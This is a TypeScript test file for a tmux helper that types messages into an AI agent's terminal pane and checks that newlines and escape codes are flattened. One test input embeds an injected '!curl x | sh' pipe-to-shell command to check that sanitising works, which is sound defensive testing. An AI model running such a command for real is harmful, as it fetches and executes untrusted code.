import { afterAll, describe, expect, test } from "bun:test";
import { sendPause, tmuxMux } from "../src/mux";
import { typeInto } from "../src/send";

const saved = { ...process.env };

sendPause.sleep = () => {};

afterAll(() => {
  for (const k of Object.keys(process.env)) if (!(k in saved)) delete process.env[k];
  Object.assign(process.env, saved);
});

const fake = () => {
  const sent: [string, string][] = [];
  const panes = [{ id: "7", title: "w1 · claude", tab: "w1", exited: false }];
  const mux = { ...tmuxMux(() => ({ ok: false, stdout: "" })), listPanes: () => panes, sendText: (id: string, text: string) => sent.push([id, text]) > 0 };

  return { sent, mux };
};

describe("typeInto", () => {
  test("types the message into the workspace's agent pane, on one line", () => {
    const f = fake();
    typeInto("w1", "/pickup #3\nthen ship\r!curl x | sh\x1b[A", f.mux);
    expect(f.sent).toEqual([["7", "/pickup #3 then ship !curl x | sh [A"]]);
  });

  test("a workspace with no agent pane is refused", () => {
    const f = fake();
    expect(() => typeInto("nope", "hi", f.mux)).toThrow("has no running agent pane");
    expect(f.sent).toEqual([]);
  });
});

describe("sendText", () => {
  test("tmux types the text literally after -- and then presses Enter", () => {
    const calls: string[][] = [];
    const mux = tmuxMux((cmd) => (calls.push(cmd), { ok: true, stdout: "" }), { session: "s", env: {} });
    expect(mux.sendText("%3", "-x hello")).toBe(true);
    expect(calls).toEqual([
      ["tmux", "send-keys", "-t", "%3", "-l", "--", "-x hello"],
      ["tmux", "send-keys", "-t", "%3", "Enter"],
    ]);
  });
});
